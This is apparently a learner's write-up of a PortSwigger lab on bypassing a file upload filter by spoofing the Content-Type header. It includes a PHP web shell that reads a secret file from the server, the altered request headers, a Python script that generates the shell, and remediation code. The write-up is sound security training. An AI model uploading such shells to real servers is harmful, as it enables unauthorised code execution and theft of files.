
# Lab: Web Shell Upload via Content-Type Restriction Bypass

- **Platform:** PortSwigger Web Security Academy
- **Category:** File Upload Vulnerabilities
- **Difficulty:** Apprentice
- **Status:** Solved
- **Date:** 2026-12-31

## 1. Objective

Bypass the application's file upload restriction by modifying the client-controlled `Content-Type` header, upload a PHP web shell, and retrieve the lab secret.

## 2. Vulnerability Summary

The application restricts file uploads by checking the HTTP `Content-Type` header.

However, this header is controlled by the client and can be modified using Burp Suite.

By changing the PHP file's MIME type to `image/jpeg`, the application accepts the file even though its actual contents are PHP code.

**Root weakness:** Trusting client-provided MIME types instead of independently validating file contents.

## 3. Proof of Concept (Burp Suite)

### Step 1: Identify the upload request

1. Start the lab and log in using the provided credentials.
2. Navigate to the avatar upload functionality.
3. Upload a normal image.
4. Open Burp Suite → Proxy → HTTP history.
5. Identify the `POST` request responsible for uploading the avatar.
6. Send the request to Repeater.

### Step 2: Prepare the PHP web shell

Create a file named `exploit.php`:

```php
<?php
echo file_get_contents('/home/carlos/secret');
?>
```

This PHP code reads the lab secret and returns it in the HTTP response.

### Step 3: Modify the upload request

In Burp Repeater, replace the uploaded image with `exploit.php`.

Find the multipart section containing the file:

**Original header:**

```http
Content-Disposition: form-data; name="avatar"; filename="exploit.php"
Content-Type: application/x-php
```

Modify the MIME type:

```http
Content-Disposition: form-data; name="avatar"; filename="exploit.php"
Content-Type: image/jpeg
```

Important:
- Keep the filename as `exploit.php`.
- Change only the file's `Content-Type`.
- Preserve the PHP payload.
- Keep the remaining multipart request structure intact.

Send the request.

### Step 4: Verify execution

1. Check whether the upload was accepted.
2. Identify the uploaded file URL from the response or HTTP history.
3. Request the uploaded PHP file.
4. The server executes the PHP code and returns the secret.
5. Submit the secret to complete the lab.

## 4. What Actually Happened?

```text
Attacker creates exploit.php
          |
          v
Changes Content-Type to image/jpeg
          |
          v
Application checks supplied MIME type
          |
          v
Upload accepted
          |
          v
PHP file stored on server
          |
          v
Attacker requests uploaded PHP file
          |
          v
Server executes PHP
          |
          v
Lab secret returned
```

**Important:** Changing `Content-Type` does not convert PHP into an image. It only changes the metadata sent in the HTTP request.

## 5. Root Cause

The application trusted a client-controlled HTTP header to validate uploaded files.

The following checks are insufficient when used alone:

- Checking only the file extension.
- Trusting the request's `Content-Type`.
- Relying on browser-side validation.

An attacker can manipulate these values using an intercepting proxy.

## 6. Impact

Depending on server configuration and application privileges, successful exploitation could result in:

- Remote code execution.
- Sensitive information disclosure.
- Application or server compromise.
- Further access to internal resources.

## 7. Secure Remediation

### Recommended controls

1. Use a strict file extension allowlist.
2. Validate actual file signatures (magic bytes).
3. Never rely exclusively on client-provided MIME types.
4. Decode and re-encode images using trusted libraries.
5. Generate random server-side filenames.
6. Store uploaded files outside the web root or in private object storage.
7. Disable script execution in upload directories.
8. Apply file size limits and least-privilege permissions.

### Java Spring Boot example

Using Apache Tika for content detection:

```java
String contentType = tika.detect(file.getInputStream());

if (!List.of("image/jpeg", "image/png").contains(contentType)) {
    throw new IllegalArgumentException("Invalid file type");
}
```

Use this alongside extension validation, image decoding, safe storage and execution isolation.

### Python FastAPI example

Using `python-magic`:

```python
import magic
from fastapi import HTTPException

content = await file.read()

mime_type = magic.from_buffer(content, mime=True)

if mime_type not in {"image/jpeg", "image/png"}:
    raise HTTPException(
        status_code=400,
        detail="Invalid file type"
    )
```

In production, also enforce file size limits, generate safe filenames and store uploads outside executable directories.

**Note:** MIME detection alone is not sufficient. Combine multiple independent security controls.

## 8. Automation Helper Script

### Objective

Automatically generate the PHP proof-of-concept file used in this lab.

### Python script: `create_lab_poc.py`

```python
from pathlib import Path

payload = """<?php
echo file_get_contents('/home/carlos/secret');
?>
"""

file_path = Path("exploit.php")
file_path.write_text(payload, encoding="utf-8")

print(f"[+] Lab web shell created: {file_path.resolve()}")
print("[+] Ready for manual upload through Burp Suite.")
```

### Execution

```bash
python create_lab_poc.py
```

### Expected output

```text
[+] Lab web shell created: /your/path/exploit.php
[+] Ready for manual upload through Burp Suite.
```

### What is automated?

- Creates the PHP file.
- Writes the lab-specific payload.
- Saves it as `exploit.php`.

### What remains manual?

- Intercepting the upload request.
- Changing the MIME type in Burp Repeater.
- Sending the modified request.
- Verifying server-side execution.

**Learning note:** The script automates file preparation, not exploitation. Understanding the HTTP request manipulation is the main objective.

## 9. Previous Lab vs Current Lab

| Previous lab | Current lab |
|---|---|
| Remote code execution via web shell upload | Web shell upload via Content-Type restriction bypass |
| Upload restriction was absent or insufficient | Application checked MIME type |
| PHP file uploaded directly | MIME header modified to bypass validation |
| Learned the execution mechanism | Learned how weak validation can be bypassed |

## 10. AppSec Takeaways

| Concept | What I learned |
|---|---|
| Content-Type | Client-controlled HTTP metadata |
| MIME validation | Identifies the claimed or detected file type |
| Magic bytes | Help identify actual file format |
| Burp Repeater | Allows manual modification and replay of HTTP requests |
| File upload bypass | Weak validation can allow unexpected file types |
| Web shell | A server-side script that can expose functionality to an attacker |
| Defense in depth | Validate file content and prevent uploaded files from executing |

### Key lesson

Never trust the HTTP `Content-Type` header as the sole source of truth for file validation.

Even if an application validates the MIME type, uploaded files should never be placed in locations where untrusted content can execute.

## 11. References

- [PortSwigger: File Upload Vulnerabilities](https://portswigger.net/web-security/file-upload)
- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [CWE-434: Unrestricted Upload of File with Dangerous Type](https://cwe.mitre.org/data/definitions/434.html)
